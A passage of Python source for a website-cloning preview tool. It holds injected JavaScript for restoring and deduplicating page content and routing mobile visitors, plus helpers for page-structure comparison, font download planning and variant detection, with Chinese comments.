CONTENT_KEEP_GUARD_JS = r"""<script data-clone-preview="content-keep">(function(){try{if(window.__cloneKeep)return;window.__cloneKeep=1;var T0=Date.now(),WIN=12000,MIN=100,REC=[],KEPT=[],measured=0,done=false,RST=new WeakSet(),GRP=1,TWN=1,EARLY=1;
function active(){return !!window.__cloneUserAct;}if(!window.__cloneActHook){window.__cloneActHook=1;['pointerdown','keydown','touchstart','wheel'].forEach(function(t){try{addEventListener(t,function(e){if(e.isTrusted)window.__cloneUserAct=1;},{capture:true,passive:true});}catch(e){}});}
function over(){return done||active()||Date.now()-T0>WIN;}
function hOf(el){try{var r=el.getBoundingClientRect();return r.width>=60?r.height:0;}catch(e){return 0;}}
var selfRm=0;function twin(r){try{var ch=r.p.children;for(var i=0;i<ch.length;i++){var c=ch[i];if(c!==r.n&&c.tagName===r.n.tagName&&sim(c,r.n)&&(hOf(c)>=r.h*0.75||(TWN&&((r.sib&&r.sib.indexOf(c)<0)||NEWS.has(c))&&hOf(c)>=MIN)))return true;}}catch(e){}return false;}
function note(n,parent){if(selfRm||over()||measured>300||!n||n.nodeType!==1||!n.isConnected||!parent||parent.nodeType!==1)return;var t=n.tagName;if(/^(SCRIPT|STYLE|LINK|TEMPLATE|NOSCRIPT|META|HTML|HEAD|BODY)$/.test(t)||n.closest('svg'))return;measured++;var h=hOf(n);if(h<MIN)return;REC.push({n:n,p:parent,next:n.nextElementSibling,prev:n.previousElementSibling,h:h,ph:hOf(parent),t:Date.now(),sib:TWN?Array.prototype.slice.call(parent.children,0,200):null});sched();}
function noteAll(parent){if(over()||!parent||parent.nodeType!==1||!parent.isConnected||!parent.children)return;var ch=parent.children;for(var i=0;i<ch.length;i++)note(ch[i],parent);}
var tm=0;function sched(){if(tm)return;tm=setTimeout(check,600);}
function grpMark(now){var by=new Map();for(var i=0;i<REC.length;i++){var r=REC[i];if(r.back||r.grp||now-r.t<550||r.n.isConnected||!r.p.isConnected)continue;var a=by.get(r.p);if(!a){a=[];by.set(r.p,a);}a.push(r);}
by.forEach(function(a,p){if(a.length<3)return;var f=a[0].n,k=0;for(var i=0;i<a.length;i++)if(a[i].n.tagName===f.tagName&&sim(a[i].n,f))k++;if(k<3)return;var s=0,ch=p.children;for(var j=0;j<ch.length;j++){var c=ch[j];if(c.tagName===f.tagName&&sim(c,f)&&hOf(c)>=MIN)s++;}if(s*3>k)return;for(var i2=0;i2<a.length;i2++)if(a[i2].n.tagName===f.tagName&&sim(a[i2].n,f)){a[i2].grp=1;a[i2].gk=k;}});}
function nt(e){return String(e.textContent||'').replace(/\s+/g,' ').trim();}
function dupText(r){try{var ch=r.p.children;for(var i=0;i<ch.length;i++){var c=ch[i];if(c!==r.n&&c.tagName===r.n.tagName&&nt(c)===nt(r.n)&&nt(c).length>0)return true;}}catch(e){}return false;}
function check(){tm=0;if(over()){return;}var now=Date.now(),rest=[];if(GRP)try{grpMark(now);}catch(e){}
for(var i=REC.length-1;i>=0;i--){var r=REC[i];if(r.dead)continue;if(r.back){rest.push(r);continue;}if(now-r.t<550){rest.push(r);continue;}if(r.n.isConnected||!r.p.isConnected)continue;if(r.grp){if(dupText(r))continue;}else{var ph=hOf(r.p);if(ph>r.ph-r.h*0.6)continue;if(twin(r))continue;}try{var nx=r.prev&&r.prev.parentNode===r.p?r.prev.nextSibling:(r.next&&r.next.parentNode===r.p?r.next:null);r.p.insertBefore(r.n,nx);r.back=1;KEPT.push(r);RST.add(r.n);r.phBack=hOf(r.p);window.__cloneKept=(window.__cloneKept||0)+1;rest.push(r);try{mo.observe(r.p,{childList:true,subtree:true});if(ro)ro.observe(r.p);}catch(e){}}catch(e){}}
rest.reverse();REC=rest;if(REC.length)sched();}
function undo(){for(var i=0;i<KEPT.length;i++){var r=KEPT[i];if(!r.back||!r.n.isConnected)continue;if(r.grp){var c2=0,ch=r.p.children;for(var j=0;j<ch.length;j++){var c=ch[j];if(!RST.has(c)&&c.tagName===r.n.tagName&&hOf(c)>=MIN)c2++;}if(c2*2>=r.gk){try{selfRm=1;r.n.remove();selfRm=0;r.back=0;r.dead=1;window.__cloneKept=(window.__cloneKept||0)-1;}catch(e){selfRm=0;}}continue;}var ph=hOf(r.p);if(ph-r.h>=r.ph*0.7){try{r.n.remove();r.back=0;window.__cloneKept=(window.__cloneKept||0)-1;}catch(e){}}}}
function wrap(P,k,pick){var d=Object.getOwnPropertyDescriptor(P,k);if(!d||typeof d.value!=='function')return;var f=d.value;P[k]=function(){try{pick(this,arguments);}catch(e){}return f.apply(this,arguments);};}
function wrapSet(P,k){var d=Object.getOwnPropertyDescriptor(P,k);if(!d||!d.set)return;Object.defineProperty(P,k,{configurable:true,enumerable:d.enumerable,get:d.get,set:function(v){try{noteAll(this);}catch(e){}d.set.call(this,v);}});}
wrap(Node.prototype,'removeChild',function(self,a){note(a[0],self);});
wrap(Node.prototype,'replaceChild',function(self,a){note(a[1],self);});
wrap(Element.prototype,'remove',function(self){note(self,self.parentNode);});
wrap(Element.prototype,'replaceChildren',function(self){noteAll(self);});
wrap(Element.prototype,'replaceWith',function(self){note(self,self.parentNode);});
wrapSet(Element.prototype,'innerHTML');wrapSet(Node.prototype,'textContent');
// 放回后的撤销不限时: 父元素里后来又长出新内容(懒挂载/滚到视口才渲染, 可能远在 12s 之后), 旧块必须撤, 否则双份
var ud=0,bump=function(){clearTimeout(ud);ud=setTimeout(undo,400);},mo=new MutationObserver(bump),ro=window.ResizeObserver?new ResizeObserver(bump):null;
setTimeout(function(){done=true;},WIN+500);
// 水合"追加而非接管": 框架在克隆里重跑时把组件当作未渲染, 在已有 SSR 块旁边再插一份同签名(同标签、class 几乎相同且
// 高度相近 ±25%; 或换了标签/class 但文案基本相同、高度差 ≤60%)的大块(allbirds 手机端 Best Sellers 轮播 394px×2)。加载后 12s 内、无手势、父元素下该签名块从 1 个变 2 个,
// 1.5s 后两块仍都在且高度仍相近 → 移除序列化的旧块, 留脚本新渲染的那份(苹果类页面"先插新再删旧"会在 1.5s 内自己删旧, 不触发)
var NEWS=new WeakSet(),PAIRS=[];
function toks(e){return String(e.className&&e.className.baseVal!==undefined?e.className.baseVal:e.className||'').split(/\s+/).filter(Boolean);}
function sim(a,b){var A=toks(a),B=toks(b);if(!A.length&&!B.length)return true;var S=new Set(A),n=0;for(var i=0;i<B.length;i++)if(S.has(B[i]))n++;return n/Math.max(A.length,B.length)>=0.6;}
// 文本签名: 同一页脚/同一组件换了标签和 class 重渲染(allbirds 页脚 footer.bg-black 801px → div.grid 526px, 链接文案相同),
// 用前 80 个词的 Jaccard 认亲
function words(e){try{return new Set(String(e.innerText||'').toLowerCase().split(/[^\p{L}\p{N}]+/u).filter(function(w){return w.length>1;}).slice(0,80));}catch(e){return new Set();}}
function tsim(a,b){var A=words(a),B=words(b);if(A.size<6||B.size<6)return false;var n=0;A.forEach(function(w){if(B.has(w))n++;});return n/Math.max(A.size,B.size)>=0.5;}
// 非幂等的客户端渲染(脚本不先清空容器就追加): 序列化 DOM 里已有上次运行追加的那批, 克隆里脚本重跑又追加一批(页底索引 3 组→6 组)。
// 解析结束后脚本新插入的元素, 同父元素下仍有一个**逐字相同**(忽略引擎自加属性)的序列化旧兄弟(约 0.35s 后查, 赶在评分/首屏之前) → 一对一移除旧的那份
// (留脚本新建、带事件绑定的)。"先插新再删旧"的页面同一轮渲染里自己删了旧的, 不会命中
var XR=/ data-(?:cb|cv[\w-]*|cssom|clone[\w-]*)="[^"]*"/g,XT=1;
// 没有文字也没有媒体的空壳(轮播库补的空 slide、占位格)彼此本来就一样, 不算重复。
// 内联样式按 CSSOM 规范化后再比: 引擎在采集期改写过旧份的 style(动画相位固化追加负的 animation-delay !important;
// 改过任何一条声明, 整个 style 属性就被浏览器重新序列化, 空白/写法都变), 脚本新建的那份还是原样书写 —— 不规范化永远对不上
var XS=/ style="([^"]*)"/g,XD=null;function nst(m,v){try{XD=XD||document.createElement('i');XD.style.cssText=v.replace(/&quot;/g,'"').replace(/&amp;/g,'&');if(XD.style.getPropertyPriority('animation-delay')==='important'&&/^\s*-/.test(XD.style.getPropertyValue('animation-delay')))XD.style.removeProperty('animation-delay');var t=XD.style.cssText;return t?' style="'+t+'"':'';}catch(e){return m;}}
function nrm(h){return h.replace(XR,'').replace(XS,nst);}
function exact(n){try{var h=n.outerHTML;if(h.length<24||h.length>200000)return null;var tc=n.textContent;if(!/\S/.test(tc)&&!n.querySelector('img,picture,video,svg,canvas,iframe'))return null;h=nrm(h);var ch=n.parentNode.children;for(var j=0;j<ch.length;j++){var c=ch[j];if(c===n||NEWS.has(c)||c.tagName!==n.tagName||c.textContent!==tc)continue;if(nrm(c.outerHTML)===h)return c;}}catch(e){}return null;}
var xtm=0;function dedupX(){xtm=0;if(over())return;var now=Date.now(),more=0;for(var i=0;i<PAIRS.length;i++){var q=PAIRS[i];if(q.x)continue;if(now-q.t<340){more=1;continue;}q.x=1;var n=q.n;if(!n.isConnected||!n.parentNode||n.parentNode.nodeType!==1)continue;
  var ex=exact(n);if(ex){try{selfRm=1;ex.remove();selfRm=0;window.__cloneHydrDedup=(window.__cloneHydrDedup||0)+1;}catch(e){selfRm=0;}}}if(more)xtm=setTimeout(dedupX,200);}
function onAdded(n){if(over()||!n||n.nodeType!==1||RST.has(n)||!n.parentNode||n.parentNode.nodeType!==1)return;if(/^(SCRIPT|STYLE|LINK|TEMPLATE|NOSCRIPT|META|HTML|HEAD|BODY)$/.test(n.tagName))return;
  NEWS.add(n);if(!DCL)return;
  // 候选队列只收可能成块的元素: 解析结束后页面常批量回填上百个 <source>/<option>/弹层模板里的小件, 把队列占满,
  // 晚到的整批追加(页底索引)就进不来了
  if(/^(SOURCE|TRACK|OPTION|OPTGROUP|BR|WBR|COL|COLGROUP|PARAM|AREA|MAP|PATH|G|USE|DEFS|TITLE|BASE|INPUT)$/i.test(n.tagName))return;
  if(PAIRS.length<1500){PAIRS.push({n:n,t:Date.now()});setTimeout(dedup,1600);if(XT&&!xtm)xtm=setTimeout(dedupX,360);}}
function dedup(){if(over())return;var now=Date.now(),rest=[];for(var i=0;i<PAIRS.length;i++){var q=PAIRS[i];if(now-q.t<1500){rest.push(q);continue;}var n=q.n;if(!n.isConnected||!n.parentNode||n.parentNode.nodeType!==1)continue;
  var a=hOf(n);if(a<MIN)continue;
  var old=null,cnt=0,ch=n.parentNode.children;for(var j=0;j<ch.length;j++){var c=ch[j];if(c===n||NEWS.has(c))continue;var b=hOf(c);if(b<MIN)continue;if(c.tagName===n.tagName&&sim(c,n)){cnt++;old=c;continue;}if(Math.abs(a-b)<=Math.max(a,b)*0.6&&tsim(c,n)){cnt++;old=c;}}
  if(cnt!==1||!old)continue;var b2=hOf(old);if(old.tagName===n.tagName&&sim(old,n)&&Math.abs(a-b2)>Math.max(a,b2)*0.25)continue;
  try{selfRm=1;old.remove();selfRm=0;window.__cloneHydrDedup=(window.__cloneHydrDedup||0)+1;}catch(e){}}PAIRS=rest;}
var addMo=new MutationObserver(function(rs){if(over()){try{addMo.disconnect();}catch(e){}return;}if(!PARSED)return;for(var i=0;i<rs.length;i++){var a=rs[i].addedNodes;for(var j=0;j<a.length;j++)onAdded(a[j]);}});
var DCL=document.readyState!=='loading',PARSED=DCL;
// 解析期插入的是序列化内容本身, 不算新块(观察器回调可能晚到解析结束后才批量送达, 不能看回调时的 readyState):
// 解析一结束(readyState→interactive, defer/module 脚本之前)把积压记录丢掉, 之后的插入才算 —— Vue 在这一段先插新块再删旧块
if(!PARSED)document.addEventListener('readystatechange',function(){if(!PARSED&&document.readyState!=='loading'){try{addMo.takeRecords();}catch(e){}PARSED=true;}});function armAdd(){try{addMo.observe(document.documentElement,{childList:true,subtree:true});}catch(e){}}
if(DCL||EARLY)armAdd();if(!DCL)document.addEventListener('DOMContentLoaded',function(){DCL=true;if(!EARLY)armAdd();});
window.__cloneKeepDbg=function(){return KEPT.map(function(r){return [r.n.tagName+'.'+String(r.n.className).slice(0,30),r.h,r.ph,hOf(r.p),r.back?1:0,r.n.isConnected?1:0];});};}catch(e){}})();</script>"""

REPLAY_DEDUPE_JS = r"""<script data-clone-preview="replay-dedupe">(function(){try{if(window.__cloneDedupe)return;window.__cloneDedupe=1;var M=[],mark=new WeakSet(),mo=new MutationObserver(function(){});mo.observe(document.documentElement,{childList:true,subtree:true});
function take(was){var rs=mo.takeRecords();if(document.readyState!=='loading')return;for(var i=0;i<rs.length;i++){var a=rs[i].addedNodes;for(var j=0;j<a.length;j++){var n=a[j];if(n.nodeType===1&&!(was&&was.indexOf(n)>=0)&&!mark.has(n)){mark.add(n);if(M.length<4000)M.push(n);}}}}
function wrap(P,k){var d=Object.getOwnPropertyDescriptor(P,k);if(!d||typeof d.value!=='function')return;var f=d.value;P[k]=function(){var was=[];for(var i=0;i<arguments.length;i++){var x=arguments[i];if(x&&x.nodeType===1&&x.isConnected)was.push(x);}mo.takeRecords();var r=f.apply(this,arguments);take(was);return r;};}
function wrapSet(P,k){var d=Object.getOwnPropertyDescriptor(P,k);if(!d||!d.set)return;Object.defineProperty(P,k,{configurable:true,enumerable:d.enumerable,get:d.get,set:function(v){mo.takeRecords();d.set.call(this,v);take(null);}});}
['appendChild','insertBefore','replaceChild'].forEach(function(k){wrap(Node.prototype,k);});
['insertAdjacentHTML','insertAdjacentElement','append','prepend','after','before','replaceWith','replaceChildren'].forEach(function(k){wrap(Element.prototype,k);});
wrapSet(Element.prototype,'innerHTML');wrapSet(Element.prototype,'outerHTML');
var R=/ data-(?:cb|cv[\w-]*|cssom|clone[\w-]*)="[^"]*"/g;
// 不可见的测量哨兵(脚本建一个隐藏 span 量字号/滚动条宽, 手里握着引用读 computed style): 它与冻结 DOM 里上一次留下的
// 同款逐字相同, 但删掉它脚本就读到脱离文档节点的空值(NaN), 按"已缩放"分支改版面(整页下移一个导航高)。
// 不可见节点删不删都不影响画面, 一律留着
function probe(m){try{if(!m.getClientRects().length)return true;var c=getComputedStyle(m);if(c.visibility==='hidden'||(c.position==='absolute'||c.position==='fixed')&&(+c.opacity===0||c.clip==='rect(0px, 0px, 0px, 0px)'||c.clipPath==='inset(50%)'))return true;var r=m.getBoundingClientRect();return r.width<=1&&r.height<=1||r.right<=0||r.bottom+scrollY<=0;}catch(e){return false;}}
function sweep(){try{take(null);var n=0;for(var i=0;i<M.length;i++){var m=M[i];if(!m||!m.isConnected||!m.parentNode)continue;var t=m.tagName;if(t==='SCRIPT'||t==='HTML'||t==='HEAD'||t==='BODY')continue;if(probe(m))continue;var h=m.outerHTML;if(h.length<24||h.length>400000)continue;h=h.replace(R,'');var tc=m.textContent,s=m.parentNode.children;for(var j=0;j<s.length;j++){var e=s[j];if(e===m||mark.has(e)||e.tagName!==t||e.textContent!==tc)continue;if(e.outerHTML.replace(R,'')===h){m.remove();M[i]=null;n++;break;}}}if(n)window.__cloneDedupeRemoved=(window.__cloneDedupeRemoved||0)+n;}catch(e){}}
window.__cloneDedupeSweep=sweep;document.addEventListener('DOMContentLoaded',function(){sweep();try{mo.disconnect();}catch(e){}});window.addEventListener('load',function(){sweep();setTimeout(sweep,800);setTimeout(sweep,2500);});}catch(e){}})();</script>"""


# ---------------------------------------------------------------------------
# 手机版(按 UA 分发的站): 探测判定 + 克隆入口路由
# ---------------------------------------------------------------------------
# 很多站对手机 UA 返回另一套页面(跳 m./3g. 子域, 或同址下发移动模板), 真机打开原站看到的
# 是手机版, 而桌面 UA 采集的克隆在手机上只能把桌面版挤窄。判定只看两个通用信号:
# 落地地址不同, 或页面骨架(标签 + class 词集合)几乎不重合。响应式站(同一份 HTML 靠媒体
# 查询切换)两侧骨架高度重合, 不会误判。
_SIG_TAG_RE = re.compile(r"<([a-zA-Z][a-zA-Z0-9-]*)\b([^>]*)>")
_SIG_CLASS_RE = re.compile(r"""\bclass\s*=\s*(?:"([^"]*)"|'([^']*)')""", re.I)
_SIG_SKIP_TAGS = {"html", "head", "body", "meta", "link", "script", "style", "noscript", "br", "template"}


def dom_signature(html: str, limit: int = 6000) -> set:
    """页面骨架词集合: 标签名与 tag.class 词(前 limit 个元素), 文本与属性值不计。"""
    out = set()
    body = html or ""
    m = re.search(r"<body\b", body, re.I)
    if m:
        body = body[m.start():]
    for i, t in enumerate(_SIG_TAG_RE.finditer(body)):
        if i >= limit:
            break
        tag = t.group(1).lower()
        if tag in _SIG_SKIP_TAGS:
            continue
        out.add(tag)
        c = _SIG_CLASS_RE.search(t.group(2) or "")
        if c:
            for w in (c.group(1) or c.group(2) or "").split():
                if not re.search(r"\d{3,}|^(active|current|cur|on|show|hide|hover|selected)$", w):
                    out.add(f"{tag}.{w}")
    return out


def _edition_url_key(url: str) -> tuple:
    p = urlsplit(url or "")
    host = (p.hostname or "").lower()
    if host.startswith("www."):
        host = host[4:]
    return host, (p.path or "/").rstrip("/") or "/"


def separate_phone_edition(desktop_url: str, desktop_html: str, phone_url: str, phone_html: str,
                           threshold: float = 0.45):
    """手机 UA 下是否是另一套页面。返回 (是否, 原因说明)。"""
    if not phone_html or len(phone_html) < 200:
        return False, "手机 UA 页为空"
    if _edition_url_key(desktop_url) != _edition_url_key(phone_url):
        return True, f"手机 UA 落地地址不同: {phone_url}"
    a, b = dom_signature(desktop_html), dom_signature(phone_html)
    if len(a) < 8 or len(b) < 8:
        return False, "骨架过小, 不判定"
    sim = len(a & b) / max(1, len(a | b))
    if sim < threshold:
        return True, f"同址下发不同模板(骨架重合 {sim:.2f} < {threshold})"
    return False, f"同一套页面(骨架重合 {sim:.2f})"


PHONE_EDITION_FILE = "index.m.html"
# 克隆入口路由: 手机 UA 打开克隆时换到手机版(与原站按 UA 分发同口径); ?clone_edition=desktop 可强制看桌面版。
# 平板(iPadOS 默认发桌面 UA、安卓平板不带 Mobile)与原站一样留在桌面版。
EDITION_ROUTER_SCRIPT = (
    '<script data-clone-preview="edition-router">(function(){try{var u=navigator.userAgent||"";'
    'if(!/iPhone|iPod|Android.+Mobile|Windows Phone|Mobile.+Firefox|HarmonyOS.+Mobile|OpenHarmony.+Mobile/i.test(u))return;'
    'if(/[?&]clone_edition=desktop/.test(location.search))return;'
    'var p=location.pathname,i=p.lastIndexOf("/");'
    'location.replace(p.slice(0,i+1)+"' + PHONE_EDITION_FILE + '"+location.search+location.hash);'
    '}catch(e){}})();</script>'
)


def inject_edition_router(html: str) -> str:
    """把入口路由插到 <head> 最前(早于时间冻结/SPA 伪装等注入, 先跳转再说); 已有则不重复。"""
    if not html or 'data-clone-preview="edition-router"' in html:
        return html
    m = re.search(r"<head\b[^>]*>", html, re.I)
    at = m.end() if m else 0
    return html[:at] + EDITION_ROUTER_SCRIPT + html[at:]


def merge_static_tree(src: Path, dst: Path) -> int:
    """手机版资源并入主工作区(CAS 文件名, 同名即同内容): 只拷主工作区没有的文件。"""
    import shutil
    n = 0
    if not src.is_dir():
        return 0
    for f in src.rglob("*"):
        if not f.is_file():
            continue
        target = dst / f.relative_to(src)
        if target.exists():
            continue
        target.parent.mkdir(parents=True, exist_ok=True)
        shutil.copy2(f, target)
        n += 1
    return n


# ---------------------------------------------------------------------------
# @font-face 下载计划: 只下浏览器确实会用到的那份字体文件
# ---------------------------------------------------------------------------
# 实测(cz 本机 250 任务): apple.com.cn 每次下 164 个字体文件 42.6MB(同一字重 woff2/woff/ttf/eot
# 四份兜底, 占全部下载字节 83%), wordpress.org 156 个 17.9MB(unicode-range 切片: 西里尔/希腊/越南
# 等页面根本没有的字符)。浏览器的取用规则是确定的:
#   ① src 列表按序取第一个"格式受支持"的 url(), 之后的兜底格式永不请求(该份加载失败才会往后走);
#   ② 带 unicode-range 的切片只在页面里出现落在范围内的字符时才请求。
# 据此把"证明不会被请求"的字体 URL 从下载队列剔除: 交付产物里它们保持原远程地址(部署环境在线时
# 浏览器照常可取, 离线时与评分渲染一致), 画面与浏览器实际行为逐字节相同。
# 保守边界: 首选份下载失败时兜底份照常补下; 含私用区(图标字体)的切片不按字符剔除; 活体加载过的一律保留。
_FONT_OK_FMT = ("woff2", "woff", "truetype", "opentype", "collection")
_FONT_BAD_EXT = (".eot", ".svg", ".svgz")
_FF_BLOCK_RE = re.compile(r"@font-face\s*\{([^{}]*)\}", re.I | re.S)
_FF_SRC_RE = re.compile(r"(?:^|[;{\s])src\s*:\s*((?:[^;\"'()]|\"[^\"]*\"|'[^']*'|\([^()]*\))+)", re.I)
_FF_URANGE_RE = re.compile(r"unicode-range\s*:\s*([^;}]+)", re.I)
_FF_URL_RE = re.compile(r"""url\(\s*(?:"([^"]*)"|'([^']*)'|([^)'"\s]+))\s*\)""", re.I)
_FF_FMT_RE = re.compile(r"""format\(\s*["']?([^"')]+)""", re.I)
_CSS_ESC_RE = re.compile(r"\\([0-9a-fA-F]{1,6})")


def _split_top_commas(text: str):
    parts, depth, quote, cur = [], 0, "", []
    for ch in text:
        if quote:
            cur.append(ch)
            if ch == quote:
                quote = ""
            continue
        if ch in "\"'":
            quote = ch
        elif ch == "(":
            depth += 1
        elif ch == ")":
            depth = max(0, depth - 1)
        elif ch == "," and depth == 0:
            parts.append("".join(cur))
            cur = []
            continue
        cur.append(ch)
    if cur:
        parts.append("".join(cur))
    return [p.strip() for p in parts if p.strip()]


def _font_entry_supported(entry: str, url: str) -> bool:
    m = _FF_FMT_RE.search(entry)
    if m:
        fmt = m.group(1).strip().lower()
        return any(fmt.startswith(f) for f in _FONT_OK_FMT)
    path = urlsplit(url).path.lower()
    return not path.endswith(_FONT_BAD_EXT)


def _parse_unicode_range(text: str):
    out = []
    for tok in text.split(","):
        tok = tok.strip().upper()
        if not tok.startswith("U+"):
            continue
        tok = tok[2:]
        try:
            if "?" in tok:
                lo, hi = int(tok.replace("?", "0"), 16), int(tok.replace("?", "F"), 16)
            elif "-" in tok:
                a, b = tok.split("-", 1)
                lo, hi = int(a, 16), int(b, 16)
            else:
                lo = hi = int(tok, 16)
        except ValueError:
            return None   # 解析不了: 当作全范围(保守)
        out.append((lo, hi))
    return out or None


def _is_private_use(lo: int, hi: int) -> bool:
    return (lo <= 0xF8FF and hi >= 0xE000) or hi >= 0xF0000


def page_codepoints(texts) -> list:
    """页面可能出现的字符全集(已排序码位): HTML 原文(含反转义) + CSS content 的 \\XXXX 转义。
    原文含脚本/JSON/属性值, 是渲染文字的超集 —— 只会多留切片, 不会少留。"""
    import html as _h
    cps = set()
    for t in texts:
        if not t:
            continue
        cps.update(map(ord, t))
        if "&" in t:
            cps.update(map(ord, _h.unescape(t)))
        if "\\" in t:
            for m in _CSS_ESC_RE.finditer(t):
                with suppress(ValueError):
                    cps.add(int(m.group(1), 16))
    return sorted(cps)


def _range_hits(ranges, cps) -> bool:
    import bisect
    for lo, hi in ranges:
        i = bisect.bisect_left(cps, lo)
        if i < len(cps) and cps[i] <= hi:
            return True
    return False


def fontface_plan(css_text: str, base_url: str, cps=None):
    """返回 (needed, skippable, fallback_of): 浏览器会请求的字体 URL / 证明不会请求的 URL /
    {兜底 URL: 它前面的首选 URL}(首选下载失败时据此补下兜底)。cps=None 时不按字符剔除。"""
    needed, skippable, fallback_of = set(), set(), {}
    if not css_text or "@font-face" not in css_text.lower():
        return needed, skippable, fallback_of
    for block in _FF_BLOCK_RE.finditer(css_text):
        body = block.group(1)
        srcs = list(_FF_SRC_RE.finditer(body))
        if not srcs:
            continue
        entries = []   # (abs_url, supported)
        for sm in srcs:
            for entry in _split_top_commas(sm.group(1)):
                um = _FF_URL_RE.search(entry)
                if not um:
                    continue
                raw = (um.group(1) or um.group(2) or um.group(3) or "").strip()
                if not raw or raw.startswith(("blob:", "#")):
                    continue
                if raw.startswith("data:"):
                    entries.append(("data:", _font_entry_supported(entry, ""), sm is srcs[-1]))
                    continue
                absu = _urljoin(base_url, raw)
                if not absu.startswith(("http://", "https://")):
                    continue
                entries.append((absu, _font_entry_supported(entry, absu), sm is srcs[-1]))
        if not entries:
            continue
        # 同一规则里多条 src 声明: 只有最后一条生效
        live_entries = [(u, ok) for u, ok, last in entries if last]
        dead = {u for u, ok, last in entries if not last}
        out_of_range = False
        if cps is not None:
            um = _FF_URANGE_RE.search(body)
            ranges = _parse_unicode_range(um.group(1)) if um else None
            if ranges and not any(_is_private_use(lo, hi) for lo, hi in ranges) \
                    and not _range_hits(ranges, cps):
                out_of_range = True
        primary = None
        for u, ok in live_entries:
            if primary is None and ok and not out_of_range:
                primary = u
                if u != "data:":
                    needed.add(u)
            else:
                dead.add(u)
                if primary not in (None, "data:") and ok:
                    fallback_of.setdefault(u, primary)
        dead.discard("data:")
        skippable |= dead
    skippable -= needed
    return needed, skippable, fallback_of


# ---- 窄屏/流式字号辅助(来自移动端适配线) ----
_FLUID_GEOM_RE = re.compile(r"(?:^|;)\s*(attr-width|attr-height|width|height|min-width|max-width|min-height|max-height|font-size|line-height|"
                            r"letter-spacing|top|left|right|bottom|margin-[a-z]+|padding-[a-z]+|gap|column-gap|row-gap)\s*:\s*"
                            r"(-?\d+(?:\.\d+)?)px\s*(!important)?(?=;|$)", re.I)


def _root_inline_varies(reads) -> bool:
    """reads: 各视口宽下 ROOT_FONT_READ_JS 的读数 [宽, html 内联px, html 计算px, body 内联px, body 计算px]。
    <html> 或 <body> 的内联 px 字号在不同宽度下相差 >1.5% 即认定由脚本按屏宽改写。"""
    for i in (1, 3):
        vals = [r[i] for r in reads if r and len(r) > i and r[i] > 0]
        if len(vals) >= 2 and max(vals) / min(vals) > 1.015:
            return True
    return False


def _subtree_sig(paths, root):
    """CV_PATHS_JS 结果里 root 及其后代的结构签名(路径 → 标签 + 子元素标签序列); root 不在则为 None。"""
    if root not in paths:
        return None
    pre = root + ">"
    return {k: (v[0], v[3]) for k, v in paths.items() if k == root or k.startswith(pre)}


def _content_diff_roots(main, other, pair, max_up=6, max_roots=8):
    """同结构、内容按加载宽度不同的子树(电商「热销」按断点取另一组商品: 窄屏首载与主页标签序列逐层相同, 只有叶子文字/图源不同,
    结构判据看不出, 手机段一直显示桌面那组商品, allbirds 手机 47)。
    叶子(无子元素)文字或媒体源 主页 ≠ 窄屏首载页, 且 0.92 倍宽对照页(另一次独立加载)与窄屏首载页相同 → 是这个宽度本来如此,
    不是每次加载随机。这些叶子在 max_up 层以内的最近公共容器(至少含 2 个这样的叶子, 根标签两页相同)作为变体根。
    根数超过 max_roots 视为整页内容在变(信息流/时间), 不用。"""
    if not pair:
        return []
    leaves = []
    for p, v in main.items():
        if not p or p.startswith("@") or v[3] or len(v) < 8:
            continue
        o, q = other.get(p), pair.get(p)
        if not o or not q or len(o) < 8 or len(q) < 8 or o[0] != v[0]:
            continue
        if (o[7], o[6]) == (v[7], v[6]) or (q[7], q[6]) != (o[7], o[6]):
            continue
        if not (o[7] or o[6]):
            continue
        leaves.append(p)
    if len(leaves) < 2:
        return []

    def lca(a, b):
        x, y = a.split(">"), b.split(">")
        k = 0
        while k < len(x) and k < len(y) and x[k] == y[k]:
            k += 1
        return ">".join(x[:k])

    clusters = []                          # [根, 叶子数, 最深叶子层数]
    for leaf in sorted(leaves):
        d = leaf.count(">") + 1
        if clusters:
            r = lca(clusters[-1][0], leaf)
            if r and r.count(">") + 1 >= max(clusters[-1][2], d) - max_up:
                clusters[-1] = [r, clusters[-1][1] + 1, max(clusters[-1][2], d)]
                continue
        clusters.append([leaf.rsplit(">", 1)[0] if ">" in leaf else leaf, 1, d])
    roots = []
    for r, n, _d in clusters:
        if n < 2 or r not in main or r not in other:
            continue
        if main[r][0] != other[r][0] or r.count(">") < 1:
            continue                       # 根标签要相同, 且不提到 body 直接子级(整页换版)
        # 换的是另一组商品, 子树结构常有细小差异(有的带折扣价 span): 不要求结构逐层相同, 其下结构判据命中的子树被这个根覆盖
        roots.append(r)
    return [] if len(roots) > max_roots else roots


def _content_follows(md, other, main, root, share=0.8):
    """root 下主页与窄屏首载页内容不同的叶子里, 桌面 UA 同宽页(md)与窄屏首载页相同的占比 ≥ share: 内容按宽度换, 不是按 UA。"""
    pre = root + ">"
    keys = [k for k, v in main.items() if (k == root or k.startswith(pre)) and k in other and k in md and len(v) > 7
            and len(other[k]) > 7 and len(md[k]) > 7 and (other[k][7], other[k][6]) != (v[7], v[6])]
    if not keys:
        return False
    return sum(1 for k in keys if (md[k][7], md[k][6]) == (other[k][7], other[k][6])) >= share * len(keys)


def _same_slot_ids(x, y):
    """两页同一序号上的两个 id 像同一个槽位每次加载换的随机名(广告位 beans_123/beans_456、aria8a6…/ariai92…):
    数字段归一后相同, 或共有 ≥4 字符前缀且两边都带数字。"""
    if re.sub(r"\d+", "#", x) == re.sub(r"\d+", "#", y):
        return True
    k = 0
    for a, b in zip(x, y):
        if a != b:
            break
        k += 1
    return k >= 4 and any(c.isdigit() for c in x) and any(c.isdigit() for c in y)


def _id_misaligned_parents(main, other, samples=None):
    """CV_PATHS_JS 两页结果里, 子元素标签序列相同而 id 序列错位的容器路径。
    错位: 同一序号两侧 id 不同, 且其中带 id 的那个在另一页整页都不存在(不是换了位置, 是另一页没有这个组件)。
    两侧都带 id、都不在对方页、且像同一槽位的随机名(_same_slot_ids)的不算: 是同一个组件换了名字, 不是各有对方没有的
    组件(sohu 平板: 广告位随机 id 命中 5 个容器 ≤ 上限, 变体根提到整个主栏, 换成广告条还没填的窄屏版, 平板 91→47;
    同站命中 13 个时超上限不提, 两种结果随命中数摆动)。samples 给了就追加 (路径, 主页 id, 窄屏 id) 供日志归因。"""
    def _all_ids(tbl):
        out = set()
        for v in tbl.values():
            if len(v) > 8 and v[8]:
                out.update(x for x in v[8].split(",") if x)
        return out
    ids_m, ids_o = _all_ids(main), _all_ids(other)
    if not ids_m or not ids_o:
        return []
    rename_ok = getattr(config, "VARIANT_ID_SLOT_RENAME", True)
    out = []
    for p, v in main.items():
        o = other.get(p)
